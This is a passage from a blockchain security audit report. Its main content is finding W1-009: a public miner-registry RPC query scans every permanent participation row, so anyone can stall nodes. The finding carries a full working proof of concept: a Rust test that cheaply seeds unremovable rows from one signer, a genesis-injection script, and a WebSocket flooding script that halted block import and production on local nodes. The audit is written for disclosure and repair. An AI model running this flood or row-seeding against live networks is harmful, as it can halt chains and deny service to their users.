    assert!((charged_d - charged_e).abs() < 1e-6, "both loops are charged the same");
    assert!(import_d > import_e, "the 2,047-label loop costs more per step");
}
```

<a id="w1-009"></a>

### W1-009: Miner registry query reads every permanent row before paging, letting anyone stall RPC nodes

| Field | Value |
|---|---|
| Severity | Medium |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `009-miner-registry-query-reads-every-permanent-row-before-paging.md` |

Miner registry query reads every permanent row before paging, letting anyone stall RPC nodes

#### Summary

Any account can cheaply add permanent miner-participation rows, and a free public query reads every one of those rows on each call, no matter how few it returns. Sending that query in bulk keeps a node's runtime busy, so the node stops importing and producing blocks for as long as the attacker keeps going.

#### Description

`MinerRegistryApi::participants_by_qblock` pages through the miners that declared participation in a qblock. It takes a cursor and a `limit` capped at 1,000 ([lib.rs:636-660](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/miner-registry/src/lib.rs#L636-660)).

It reads, decodes and sorts every row of the qblock first, and applies the cursor and the limit only at the end. The cursor and limit make the answer smaller, not the work.

```rust
let mut entries: Vec<(T::AccountId, ParticipationRecordOf<T>)> =
    ParticipantsByQBlock::<T>::iter_prefix(qblock_id)   // every row of the qblock
        .filter(|(account, _)| start_after.as_ref().map(|cursor| account > cursor).unwrap_or(true))
        .collect();
entries.sort_unstable_by(|(a, _), (b, _)| a.cmp(b));
entries.truncate(limit);                                  // limit applied only here
```

The rows come from `participate`, which any signed account with a stored descriptor can call once per candidate qblock ([lib.rs:579-625](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/miner-registry/src/lib.rs#L579-625)). There is no cap on rows per qblock and no deposit for a row.

Nothing ever removes a row. `clear_descriptor` refunds the descriptor deposit and drops the latest-participation marker, but leaves the row in place ([lib.rs:558-572](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/miner-registry/src/lib.rs#L558-572)). The pallet has no hooks, and the runtime blocks Root's raw storage deletion calls.

This also departs from Quip's on-chain miner data plan, which says to keep only each account's latest participation "so chain state grows by account, not by `(qblock_id, account)`".

One signer can create rows for many accounts. [`Utility::as_derivative`](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/utility/src/lib.rs#L265) acts as a separate derived account for each index. A single signed `batch_all` can fund a derived account, file a minimal descriptor, participate, clear the descriptor and send the funds back, row after row.

In the PoC one such extrinsic adds 568 rows for about 0.0023 QUIP each, and every deposit and transfer comes back. One extrinsic per block gives about 57,000 rows per 100-block round.

The query is free and open to anyone. The runtime exports it ([apis.rs:360-366](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/apis.rs#L360-366)), and the standard `state_call` RPC runs it with no safe-mode gate and no timeout ([state/mod.rs:37-39](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/rpc-api/src/state/mod.rs#L37-L39), [state\_full.rs:197-211](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/rpc/src/state/state_full.rs#L197-L211)).

Every runtime call holds one of 64 Wasm instance slots for its whole run, and the next caller waits with no timeout ([runtime.rs:121-130](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/executor/wasmtime/src/runtime.rs#L121-L130), [instance\_wrapper.rs:130](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/executor/wasmtime/src/instance_wrapper.rs#L130)). RPC queries share these slots with block import, block production and transaction checks.

Once a qblock holds enough rows, a steady stream of these queries keeps every slot busy, and the node's own block work waits behind them. One WebSocket connection is enough, because the RPC server runs each message as its own task.

On a local two-node network at the audited commit, each query costs about 7 microseconds per row. With 57,000 rows, a flooded node imported one block every 25 seconds instead of every 6, and with 122,000 rows it imported 1 block in two minutes while a flooded block author produced none.

The same flood against a qblock with no rows answered 2.77 million queries with no lag at all. The stall comes from the row scan, not from the request rate.

At 524,289 rows on one qblock, the first-page query fails on every call. Collecting the rows needs more than the 32 MiB a single runtime allocation may take.

#### Impact (Medium)

After a one-time seeding of about 130 QUIP in fees, whose rows stay forever, any account can keep any node that serves standard RPC from importing or producing blocks for as long as it keeps querying. Where validators serve public RPC, enough of them can be stalled to halt the chain until the flood stops.

#### Mitigation

- Page without collecting the whole qblock in [`participants_by_qblock`](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/miner-registry/src/lib.rs#L636-660). Iterate in storage order from the cursor's storage key, for example with `iter_prefix_from` and the last returned key as the cursor, and stop after `limit` rows, so one call reads at most `limit` rows.
- Bound the rows. Cap participants per qblock and charge a per-row deposit, or follow the miner data plan: keep only the latest participation per account and leave per-qblock history to events.
- Keep validator RPC private, and put public RPC nodes behind a proxy that limits concurrent requests per client.

#### Proof of Concept

The PoC has two parts, both run at commit `28e2436` on a 16-vCPU AMD EPYC host. The first is a runtime integration test that runs the real Wasm runtime through the executor the node uses. It shows one signer writing permanent rows through `as_derivative`, and it times the query at growing row counts. The second runs two local nodes from the release binary with the rows in genesis, floods one of them over a single local WebSocket connection, and measures block import, block production and recovery. Everything binds to 127.0.0.1.

##### Part 1: runtime test

Place the file at `runtime/tests/miner_registry_scan_poc.rs` and run:

```sh
WASM_BUILD_TOOLCHAIN=1.95.0 cargo test --release -p quip-protocol-runtime --test miner_registry_scan_poc -- --nocapture --test-threads 1
```

```rust
//! PoC: `MinerRegistryApi::participants_by_qblock` reads, decodes and sorts
//! every participation row of a qblock before it applies `limit`, and any
//! funded account can add unremovable rows for many distinct accounts from a
//! single signer.
//!
//! * `test_POC_OneSignerAddsUnremovableRows`: one funded account, in one
//!   signed `Utility::batch_all`, funds derivative accounts, files a minimal
//!   descriptor for each, makes each participate in the candidate qblock,
//!   clears each descriptor (deposit refunded) and sweeps each account back
//!   (account reaped). The participation rows survive all of it.
//! * `test_POC_ParticipantsByQBlockScansWholePrefix`: seeds qblocks with
//!   1k / 20k / 122k / 524,289 rows and times the runtime API through the
//!   Wasm executor the node uses, with a cursor that filters out every row
//!   and `limit = 1`, so the response is empty while the work is the full
//!   prefix. At 524,289 rows a first-page query fails outright.
//!
//! The executor here runs over an in-memory trie, so timings are a lower
//! bound for a node reading the same state from RocksDB.

use codec::{Decode, Encode};
use frame_support::dispatch::{DispatchClass, GetDispatchInfo};
use pallet_miner_registry::{
    LogLevel, MinerKind, MinerSpec, NodeDescriptorInput, NodeDescriptorV1Input, ParticipationRecord,
};
use quip_protocol_runtime::{
    native_tx_extension, AccountId, Address, Header, Nonce, Runtime, RuntimeCall,
    RuntimeGenesisConfig, SignedPayload, UncheckedExtrinsic, MILLI_UNIT, SLOT_DURATION, UNIT,
    WASM_BINARY,
};
use quip_transaction_crypto::{account_id_from_public, HybridPair, HybridTxSignature};
use sc_executor::WasmExecutor;
use sp_consensus_babe::{
    digests::{PreDigest, SecondaryPlainPreDigest},
    Slot, BABE_ENGINE_ID,
};
use sp_core::{
    traits::{CallContext, CodeExecutor, RuntimeCode, WrappedRuntimeCode},
    Pair as _, H256,
};
use sp_io::{SubstrateHostFunctions, TestExternalities};
use sp_runtime::{
    generic, traits::Header as _, ApplyExtrinsicResult, BuildStorage, Digest, DigestItem,
    StateVersion, Storage,
};
use std::time::{Duration, Instant};

type Executor = WasmExecutor<SubstrateHostFunctions>;

/// One runtime call, made the way the node makes it.
fn call_result(
    executor: &Executor,
    state: &mut TestExternalities,
    method: &str,
    data: &[u8],
    context: CallContext,
) -> Result<Vec<u8>, String> {
    static CODE_HASH: std::sync::OnceLock<Vec<u8>> = std::sync::OnceLock::new();
    let wasm = WASM_BINARY.expect("this test needs the Wasm runtime build");
    let fetcher = WrappedRuntimeCode(wasm.into());
    let code = RuntimeCode {
        code_fetcher: &fetcher,
        heap_pages: None,
        hash: CODE_HASH.get_or_init(|| sp_core::blake2_256(wasm).to_vec()).clone(),
    };
    let (result, native) = executor.call(&mut state.ext(), &code, method, data, context);
    assert!(!native, "{method} must run in Wasm");
    result.map_err(|error| error.to_string())
}

fn call(executor: &Executor, state: &mut TestExternalities, method: &str, data: &[u8]) -> Vec<u8> {
    call_result(executor, state, method, data, CallContext::Onchain)
        .unwrap_or_else(|error| panic!("{method} failed: {error}"))
}

fn header_for(number: u32, parent: H256, slot: u64) -> Header {
    let pre_digest = PreDigest::SecondaryPlain(SecondaryPlainPreDigest {
        authority_index: 0,
        slot: Slot::from(slot),
    });
    Header::new(
        number,
        H256::zero(),
        H256::zero(),
        parent,
        Digest { logs: vec![DigestItem::PreRuntime(BABE_ENGINE_ID, pre_digest.encode())] },
    )
}

fn timestamp(slot: u64) -> UncheckedExtrinsic {
    generic::UncheckedExtrinsic::<Address, RuntimeCall, quip_protocol_runtime::Signature, quip_protocol_runtime::TxExtension>::new_bare(
        pallet_timestamp::Call::<Runtime>::set { now: SLOT_DURATION * slot }.into(),
    )
    .into()
}

/// The smallest descriptor `set_descriptor` accepts: one-byte id and name,
/// no host, no port, no RPC endpoints, one bare CPU miner.
fn minimal_descriptor() -> RuntimeCall {
    pallet_miner_registry::Call::<Runtime>::set_descriptor {
        descriptor: NodeDescriptorInput::V1(NodeDescriptorV1Input {
            node_id: b"a".to_vec().try_into().unwrap(),
            node_name: b"b".to_vec().try_into().unwrap(),
            public_host: None,
            public_port: None,
            rpc_endpoints: Default::default(),
            auto_mine: false,
            log_level: LogLevel::Info,
            miners: vec![MinerSpec { kind: MinerKind::Cpu, label: None, backend: None, device_id: None }]
                .try_into()
                .unwrap(),
        }),
    }
    .into()
}

fn as_derivative(index: u16, call: RuntimeCall) -> RuntimeCall {
    pallet_utility::Call::<Runtime>::as_derivative { index, call: Box::new(call) }.into()
}

/// The five calls that add one unremovable participation row for a fresh
/// derivative account and then hand every planck back to the signer.
fn row_calls(attacker: &AccountId, index: u16, qblock_id: u64) -> Vec<RuntimeCall> {
    let derivative = pallet_utility::derivative_account_id(attacker.clone(), index);
    vec![
        pallet_balances::Call::<Runtime>::transfer_allow_death {
            dest: Address::Id(derivative),
            value: 3 * MILLI_UNIT,
        }
        .into(),
        as_derivative(index, minimal_descriptor()),
        as_derivative(
            index,
            pallet_miner_registry::Call::<Runtime>::participate {
                qblock_id,
                kind: MinerKind::Cpu,
                budget_seconds: None,
            }
            .into(),
        ),
        as_derivative(index, pallet_miner_registry::Call::<Runtime>::clear_descriptor {}.into()),
        as_derivative(
            index,
            pallet_balances::Call::<Runtime>::transfer_all {
                dest: Address::Id(attacker.clone()),
                keep_alive: false,
            }
            .into(),
        ),
    ]
}

fn batch(attacker: &AccountId, rows: u16, qblock_id: u64) -> RuntimeCall {
    let calls = (0..rows).flat_map(|i| row_calls(attacker, i, qblock_id)).collect();
    pallet_utility::Call::<Runtime>::batch_all { calls }.into()
}

#[test]
#[allow(non_snake_case)]
fn test_POC_OneSignerAddsUnremovableRows() {
    let executor = Executor::builder().build();

    let attacker = HybridPair::from_seed_slice(&[0xA7; 32]).expect("valid seed");
    let attacker_id = account_id_from_public(&attacker.public());
    let genesis: Storage = RuntimeGenesisConfig {
        balances: pallet_balances::GenesisConfig {
            balances: vec![(attacker_id.clone(), 1_000 * UNIT)],
            ..Default::default()
        },
        ..Default::default()
    }
    .build_storage()
    .expect("genesis builds");
    let genesis_hash =
        TestExternalities::new(genesis.clone()).execute_with(|| frame_system::BlockHash::<Runtime>::get(0));

    let sign = |call: RuntimeCall, nonce: Nonce| -> UncheckedExtrinsic {
        TestExternalities::new(genesis.clone()).execute_with(|| {
            let ext = native_tx_extension(generic::Era::Immortal, nonce, 0);
            let payload = SignedPayload::new(call.clone(), ext.clone()).expect("payload builds");
            let signature = payload.using_encoded(|bytes| HybridTxSignature::sign(&attacker, bytes));
            generic::UncheckedExtrinsic::new_signed(call, Address::Id(attacker_id.clone()), signature, ext).into()
        })
    };

    // On a fresh chain the candidate qblock is 1.
    let candidate = TestExternalities::new(genesis.clone())
        .execute_with(|| pallet_quantum_pow::Pallet::<Runtime>::latest_qblock_id().unwrap_or(0) + 1);
    assert_eq!(candidate, 1);

    // Size the batch to the per-extrinsic Normal limit.
    let limits = <Runtime as frame_system::Config>::BlockWeights::get();
    let max_ext = limits.get(DispatchClass::Normal).max_extrinsic.unwrap().ref_time();
    let w = |rows: u16| sign(batch(&attacker_id, rows, candidate), 0).get_dispatch_info().total_weight().ref_time();
    let per_row = w(2) - w(1);
    let rows = ((max_ext - (w(1) - per_row)) / per_row) as u16;
    let xt = sign(batch(&attacker_id, rows, candidate), 0);
    let declared = xt.get_dispatch_info().total_weight().ref_time();
    assert!(declared <= max_ext);
    println!(
        "[rows] one signed batch_all carries {rows} rows: {:.3} ms declared per row, {:.3} s declared total, {} bytes",
        per_row as f64 / 1e9,
        declared as f64 / 1e12,
        xt.encoded_size()
    );

    let mut state = TestExternalities::new(genesis.clone());
    let free = |s: &mut TestExternalities| s.execute_with(|| frame_system::Account::<Runtime>::get(&attacker_id).data.free);
    let before = free(&mut state);
    call(&executor, &mut state, "Core_initialize_block", &header_for(1, genesis_hash, 1).encode());
    for xt in [timestamp(1), xt] {
        let out = call(&executor, &mut state, "BlockBuilder_apply_extrinsic", &xt.encode());
        assert_eq!(ApplyExtrinsicResult::decode(&mut &out[..]).unwrap(), Ok(Ok(())));
    }
    call(&executor, &mut state, "BlockBuilder_finalize_block", &[]);
    let after = free(&mut state);

    state.execute_with(|| {
        let listed = pallet_miner_registry::ParticipantsByQBlock::<Runtime>::iter_prefix(candidate).count();
        let counted = pallet_miner_registry::ParticipantCountByQBlock::<Runtime>::get(candidate);
        let descriptors = pallet_miner_registry::NodeDescriptors::<Runtime>::iter().count();
        let first = pallet_utility::derivative_account_id(attacker_id.clone(), 0);
        let reaped = !frame_system::Account::<Runtime>::contains_key(&first);
        println!(
            "[rows] after the block: {listed} rows for qblock {candidate} (counter {counted}), {descriptors} descriptors left, derivative accounts reaped: {reaped}"
        );
        assert_eq!(listed, rows as usize, "every derivative left a permanent row");
        assert_eq!(descriptors, 0, "every descriptor was cleared and its deposit refunded");
        assert!(reaped, "the derivative account no longer exists, its row does");
    });
    let fee = before - after;
    println!(
        "[rows] attacker paid {:.6} QUIP in fees for {rows} rows ({:.6} QUIP per row); every transferred planck came back",
        fee as f64 / UNIT as f64,
        fee as f64 / UNIT as f64 / rows as f64
    );
}

fn median(mut v: Vec<Duration>) -> Duration {
    v.sort();
    v[v.len() / 2]
}

#[test]
#[allow(non_snake_case)]
fn test_POC_ParticipantsByQBlockScansWholePrefix() {
    let executor = Executor::builder().build();
    let sizes: [(u64, u32); 4] = [(11, 1_000), (12, 20_000), (13, 122_000), (14, 524_289)];

    // Seed the rows directly; the first test shows how an attacker writes them.
    let started = Instant::now();
    let genesis: Storage = RuntimeGenesisConfig::default().build_storage().expect("genesis builds");
    let mut ext = TestExternalities::new(genesis);
    ext.execute_with(|| {
        for (qblock_id, rows) in sizes {
            for i in 0..rows {
                let account = AccountId::from(sp_core::blake2_256(&(qblock_id, i).encode()));
                pallet_miner_registry::ParticipantsByQBlock::<Runtime>::insert(
                    qblock_id,
                    &account,
                    ParticipationRecord { qblock_id, kind: MinerKind::Cpu, budget_seconds: None, updated_at: 1u32 },
                );
            }
            pallet_miner_registry::ParticipantCountByQBlock::<Runtime>::insert(qblock_id, rows);
        }
    });
    ext.commit_all().expect("commit");
    let (raw, root) = ext.into_raw_snapshot();
    let mut state = TestExternalities::from_raw_snapshot(raw, root, StateVersion::V1);
    println!("[scan] seeded {} rows in {:.1} s", sizes.iter().map(|s| s.1 as u64).sum::<u64>(), started.elapsed().as_secs_f64());

    let time = |state: &mut TestExternalities, method: &str, data: &[u8]| -> (Duration, Result<Vec<u8>, String>) {
        let start = Instant::now();
        let result = call_result(&executor, state, method, data, CallContext::Offchain);
        (start.elapsed(), result)
    };

    let (baseline, _) = time(&mut state, "Core_version", &[]);
    println!("[scan] baseline Core_version call: {:.2} ms", baseline.as_secs_f64() * 1e3);

    let max_cursor = Some(AccountId::from([0xff; 32]));
    for (qblock_id, rows) in sizes {
        // Cursor past every account, limit 1: the answer is always empty.
        let data = (qblock_id, max_cursor.clone(), 1u32).encode();
        let mut runs = Vec::new();
        for _ in 0..3 {
            let (elapsed, result) = time(&mut state, "MinerRegistryApi_participants_by_qblock", &data);
            let out = result.expect("cursor query succeeds");
            let page = Vec::<(AccountId, ParticipationRecord<u32>)>::decode(&mut &out[..]).unwrap();
            assert!(page.is_empty(), "the cursor filters out every row");
            runs.push(elapsed);
        }
        let t = median(runs);
        println!(
            "[scan] qblock {qblock_id}: {rows:>7} rows, cursor past all, limit 1 -> empty page in {:>9.2} ms ({:.0} ns per row)",
            t.as_secs_f64() * 1e3,
            t.as_secs_f64() * 1e9 / rows as f64
        );

        // First page, limit 1: one row back, unless the collect overflows.
        let data = (qblock_id, None::<AccountId>, 1u32).encode();
        let (elapsed, result) = time(&mut state, "MinerRegistryApi_participants_by_qblock", &data);
        match result {
            Ok(out) => {
                let page = Vec::<(AccountId, ParticipationRecord<u32>)>::decode(&mut &out[..]).unwrap();
                println!(
                    "[scan] qblock {qblock_id}: {rows:>7} rows, first page, limit 1 -> {} row in {:>9.2} ms",
                    page.len(),
                    elapsed.as_secs_f64() * 1e3
                );
                assert_eq!(page.len(), 1);
            }
            Err(error) => {
                println!(
                    "[scan] qblock {qblock_id}: {rows:>7} rows, first page, limit 1 -> FAILED after {:.2} ms: {}",
                    elapsed.as_secs_f64() * 1e3,
                    error.lines().next().unwrap_or_default()
                );
                assert!(rows >= 524_289, "only the oversized prefix should fail");
            }
        }
    }
}
```

Output:

```
[rows] one signed batch_all carries 568 rows: 2.284 ms declared per row, 1.298 s declared total, 71570 bytes
[rows] after the block: 568 rows for qblock 1 (counter 568), 0 descriptors left, derivative accounts reaped: true
[rows] attacker paid 1.298239 QUIP in fees for 568 rows (0.002286 QUIP per row); every transferred planck came back
[scan] seeded 667289 rows in 5.3 s
[scan] qblock 11:    1000 rows, cursor past all, limit 1 -> empty page in      4.50 ms (4504 ns per row)
[scan] qblock 12:   20000 rows, cursor past all, limit 1 -> empty page in    105.59 ms (5279 ns per row)
[scan] qblock 13:  122000 rows, cursor past all, limit 1 -> empty page in    691.54 ms (5668 ns per row)
[scan] qblock 14:  524289 rows, cursor past all, limit 1 -> empty page in   2744.00 ms (5234 ns per row)
[scan] qblock 14:  524289 rows, first page, limit 1 -> FAILED after 2793.03 ms: Execution aborted due to trap: host code panicked while being called by the runtime: Failed to allocate memory: "Requested allocation size is too large"
test result: ok. 2 passed; 0 failed
```

##### Part 2: local two-node network

`inject_rows.py` writes N rows into a raw `dev` chain spec's genesis, exactly as N participating accounts would leave them. `nodes.sh` starts node A, the only block author, and node B, a full node that imports A's blocks, both from the release `quip-network-node` built at `28e2436` with RPC on 127.0.0.1 and `--rpc-methods safe`. `flood.py` keeps 400 queries in flight on one WebSocket connection for 120 seconds while it polls both nodes' best block. Each query uses a cursor past every account and `limit = 1`, so every answer is an empty page.

```sh
bash nodes.sh 57000              # or 122000
python3 flood.py b 400 120 1     # flood the importer; "a" floods the author; qblock 2 is the empty control
```

| Run                                 | Rows on qblock | Idle query | During the 120 s flood                                                                                                                | After the flood                                                                 |
| ----------------------------------- | -------------- | ---------- | ------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------- |
| Flood the importer (B)              | 57,000         | 394 ms     | B imported 4 blocks while A produced 20, lag reached 17                                                                               | B caught up as soon as the queued queries drained, 15 s after the flood stopped |
| Flood the importer (B)              | 122,000        | 844 ms     | B imported 1 block while A produced 20, lag reached 23                                                                                | B caught up as soon as the queued queries drained, 36 s after the flood stopped |
| Flood the author (A)                | 122,000        | 933 ms     | A produced no blocks for 2.5 minutes and logged "Discarding proposal for slot ...; block production took too long"; B stalled with it | Production resumed once the queued queries drained                              |
| Control: flood B on an empty qblock | 0              | under 1 ms | 2,771,798 queries answered, lag 0 throughout                                                                                          | Nothing to recover                                                              |

Excerpt of the 122,000-row importer run:

```
[  21.1s] best A=15 B=15 lag=0
[  22.2s] FLOOD START on B: 400 in flight, 120s
[  51.1s] best A=20 B=15 lag=5
[  81.3s] best A=25 B=15 lag=10
[ 111.3s] best A=30 B=16 lag=14
[ 141.4s] best A=35 B=16 lag=19
[ 142.4s] FLOOD STOP sending; draining 399 in flight
[ 174.6s] best A=40 B=17 lag=23
[ 177.6s] best A=41 B=41 lag=0
[ 179.0s] FLOOD DRAINED: 1537 calls answered, 0 errors, latency median 40.8s max 75.7s, drain took 36.5s
```

`inject_rows.py`:

```python
#!/usr/bin/env python3
"""Inject N MinerRegistry::ParticipantsByQBlock rows for one qblock into a raw
chain spec's genesis, exactly as N accounts calling `participate` would leave
them (the runtime PoC shows one signer can write them through as_derivative).

usage: inject_rows.py <raw-spec-in> <raw-spec-out> <qblock_id> <rows>
"""
import hashlib, json, sys

M = (1 << 64) - 1
P1, P2, P3, P4, P5 = (0x9E3779B185EBCA87, 0xC2B2AE3D27D4EB4F, 0x165667B19E3779F9,
                      0x85EBCA77C2B2AE63, 0x27D4EB2F165667C5)

def rotl(x, r):
    return ((x << r) | (x >> (64 - r))) & M

def rnd(acc, v):
    return (rotl((acc + v * P2) & M, 31) * P1) & M

def merge(acc, v):
    return ((acc ^ rnd(0, v)) * P1 + P4) & M

def xxh64(d, seed):
    n, p = len(d), 0
    u64 = lambda i: int.from_bytes(d[i:i + 8], "little")
    if n >= 32:
        v = [(seed + P1 + P2) & M, (seed + P2) & M, seed & M, (seed - P1) & M]
        while p + 32 <= n:
            v = [rnd(v[k], u64(p + 8 * k)) for k in range(4)]
            p += 32
        h = (rotl(v[0], 1) + rotl(v[1], 7) + rotl(v[2], 12) + rotl(v[3], 18)) & M
        for x in v:
            h = merge(h, x)
    else:
        h = (seed + P5) & M
    h = (h + n) & M
    while p + 8 <= n:
        h = (rotl(h ^ rnd(0, u64(p)), 27) * P1 + P4) & M
        p += 8
    if p + 4 <= n:
        h = (rotl(h ^ ((int.from_bytes(d[p:p + 4], "little") * P1) & M), 23) * P2 + P3) & M
        p += 4
    while p < n:
        h = (rotl(h ^ ((d[p] * P5) & M), 11) * P1) & M
        p += 1
    h ^= h >> 33; h = (h * P2) & M
    h ^= h >> 29; h = (h * P3) & M
    return h ^ (h >> 32)

def twox128(b):
    return xxh64(b, 0).to_bytes(8, "little") + xxh64(b, 1).to_bytes(8, "little")

def b2_128concat(b):
    return hashlib.blake2b(b, digest_size=16).digest() + b

assert twox128(b"System").hex() == "26aa394eea5630e07c48ae0c9558cef7", "twox128 self-check"

src, dst, qblock_id, rows = sys.argv[1], sys.argv[2], int(sys.argv[3]), int(sys.argv[4])
spec = json.load(open(src))
top = spec["genesis"]["raw"]["top"]

q = qblock_id.to_bytes(8, "little")
prefix = twox128(b"MinerRegistry") + twox128(b"ParticipantsByQBlock") + b2_128concat(q)
# ParticipationRecord { qblock_id, kind: Cpu, budget_seconds: None, updated_at: 0 }
value = "0x" + (q + b"\x00" + b"\x00" + (0).to_bytes(4, "little")).hex()
for i in range(rows):
    account = hashlib.blake2b(b"poc-row" + i.to_bytes(4, "little"), digest_size=32).digest()
    top["0x" + (prefix + b2_128concat(account)).hex()] = value
count_key = twox128(b"MinerRegistry") + twox128(b"ParticipantCountByQBlock") + b2_128concat(q)
top["0x" + count_key.hex()] = "0x" + rows.to_bytes(4, "little").hex()

json.dump(spec, open(dst, "w"))
print(f"injected {rows} rows for qblock {qblock_id}; genesis now has {len(top)} keys")
```

`nodes.sh`:

```bash
#!/usr/bin/env bash
# Local-only two-node dev network with N participation rows in genesis.
# usage: nodes.sh <rows> ; RPC bound to 127.0.0.1 only (no --rpc-external).
set -euo pipefail
ROWS=${1:-122000}
DIR=/root/poc-mr
BIN=/root/quip-validator/target/release/quip-network-node
pkill -f "[q]uip-network-node.*poc-mr" 2>/dev/null || true
sleep 2
rm -rf "$DIR/a" "$DIR/b"
mkdir -p "$DIR"
cd "$DIR"

"$BIN" build-spec --chain dev --raw --disable-default-bootnode 2>/dev/null > dev-raw.json
python3 inject_rows.py dev-raw.json dev-rows.json 1 "$ROWS"

KEY_A=0000000000000000000000000000000000000000000000000000000000000001
echo -n "$KEY_A" > node-key-a
PEER_A=$("$BIN" key inspect-node-key --file node-key-a)

"$BIN" --chain dev-rows.json --base-path "$DIR/a" --alice --validator --force-authoring \
  --node-key "$KEY_A" --port 30333 --rpc-port 9944 --no-mdns --no-prometheus \
  --rpc-methods safe > a.log 2>&1 &
sleep 5
"$BIN" --chain dev-rows.json --base-path "$DIR/b" --node-key 0000000000000000000000000000000000000000000000000000000000000002 \
  --port 30334 --rpc-port 9945 --no-mdns --no-prometheus --rpc-methods safe \
  --bootnodes "/ip4/127.0.0.1/tcp/30333/p2p/$PEER_A" > b.log 2>&1 &
echo "nodes started: A peer $PEER_A"
```

`flood.py`:

```python
#!/usr/bin/env python3
"""Local-only DoS measurement for MinerRegistryApi_participants_by_qblock.

Node A (validator/author) RPC on 127.0.0.1:9944, node B (full node, imports
A's blocks) on 127.0.0.1:9945. The script polls both nodes' best block and
floods one target with concurrent state_call requests over ONE WebSocket
connection, keeping `inflight` requests outstanding.

usage: flood.py <target: a|b> <inflight> <flood_seconds> <qblock_id>
"""
import asyncio, json, sys, time
import websockets

A, B = "ws://127.0.0.1:9944", "ws://127.0.0.1:9945"
target, inflight, flood_s, qblock_id = sys.argv[1], int(sys.argv[2]), float(sys.argv[3]), int(sys.argv[4])
URL = A if target == "a" else B
# (qblock_id: u64, start_after: Some([0xff; 32]), limit: 1u32): empty answer, full scan.
PAYLOAD = "0x" + qblock_id.to_bytes(8, "little").hex() + "01" + "ff" * 32 + (1).to_bytes(4, "little").hex()
T0 = time.time()
stop_monitor = False

def ts():
    return f"{time.time() - T0:6.1f}s"

async def rpc(ws, method, params, rid=1):
    await ws.send(json.dumps({"jsonrpc": "2.0", "id": rid, "method": method, "params": params}))
    return json.loads(await ws.recv())

async def monitor():
    async with websockets.connect(A, max_size=None, ping_interval=None) as wa, \
               websockets.connect(B, max_size=None, ping_interval=None) as wb:
        while not stop_monitor:
            try:
                a = int((await asyncio.wait_for(rpc(wa, "chain_getHeader", []), 30))["result"]["number"], 16)
                b = int((await asyncio.wait_for(rpc(wb, "chain_getHeader", []), 30))["result"]["number"], 16)
                print(f"[{ts()}] best A={a} B={b} lag={a - b}", flush=True)
            except asyncio.TimeoutError:
                print(f"[{ts()}] monitor: header query timed out", flush=True)
            await asyncio.sleep(3)

async def single_latency(n=5):
    async with websockets.connect(URL, max_size=None, ping_interval=None) as ws:
        lat = []
        for i in range(n):
            t = time.time()
            r = await rpc(ws, "state_call", ["MinerRegistryApi_participants_by_qblock", PAYLOAD], i)
            lat.append(time.time() - t)
            assert r.get("result") == "0x00", r
        lat.sort()
        print(f"[{ts()}] idle single-call latency on {target.upper()}: median {lat[n // 2] * 1e3:.0f} ms "
              f"(min {lat[0] * 1e3:.0f}, max {lat[-1] * 1e3:.0f}); response 0x00 = empty page", flush=True)

async def flood():
    async with websockets.connect(URL, max_size=None, ping_interval=None, max_queue=None) as ws:
        sent, lat, done, errors, nid = {}, [], 0, 0, 0
        async def send_one():
            nonlocal nid
            nid += 1
            sent[nid] = time.time()
            await ws.send(json.dumps({"jsonrpc": "2.0", "id": nid, "method": "state_call",
                                      "params": ["MinerRegistryApi_participants_by_qblock", PAYLOAD]}))
        print(f"[{ts()}] FLOOD START on {target.upper()}: {inflight} in flight, {flood_s:.0f}s", flush=True)
        for _ in range(inflight):
            await send_one()
        end = time.time() + flood_s
        stopped_at = None
        while sent:
            msg = json.loads(await ws.recv())
            t = sent.pop(msg.get("id"), None)
            if t is not None:
                lat.append(time.time() - t)
                done += 1
            if "error" in msg:
                errors += 1
            if time.time() < end:
                await send_one()
            elif stopped_at is None:
                stopped_at = time.time()
                print(f"[{ts()}] FLOOD STOP sending; draining {len(sent)} in flight", flush=True)
        lat.sort()
        print(f"[{ts()}] FLOOD DRAINED: {done} calls answered, {errors} errors, latency median "
              f"{lat[len(lat) // 2]:.1f}s max {lat[-1]:.1f}s, drain took {time.time() - stopped_at:.1f}s", flush=True)

async def main():
    global stop_monitor
    mon = asyncio.create_task(monitor())
    await asyncio.sleep(12)
    await single_latency()
    await asyncio.sleep(6)
    await flood()
    print(f"[{ts()}] recovery window", flush=True)
    await asyncio.sleep(60)
    stop_monitor = True
    await mon

asyncio.run(main())
```

<a id="w1-010"></a>

### W1-010: Compute mempool submission weight is benchmarked only on a cache-friendly graph layout

| Field | Value |
|---|---|
| Severity | Low |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `010-compute-mempool-submission-weight-is-benchmarked-only-on-a-c.md` |

Compute mempool submission weight is benchmarked only on a cache-friendly graph layout

#### Summary

The weight charged for a compute mempool solution submission was measured on a neat ring-shaped graph. A proposer can post a graph of the same size with scattered node IDs and random edges, and every submission scored against it then costs about 1.5 times its charge.

#### Description

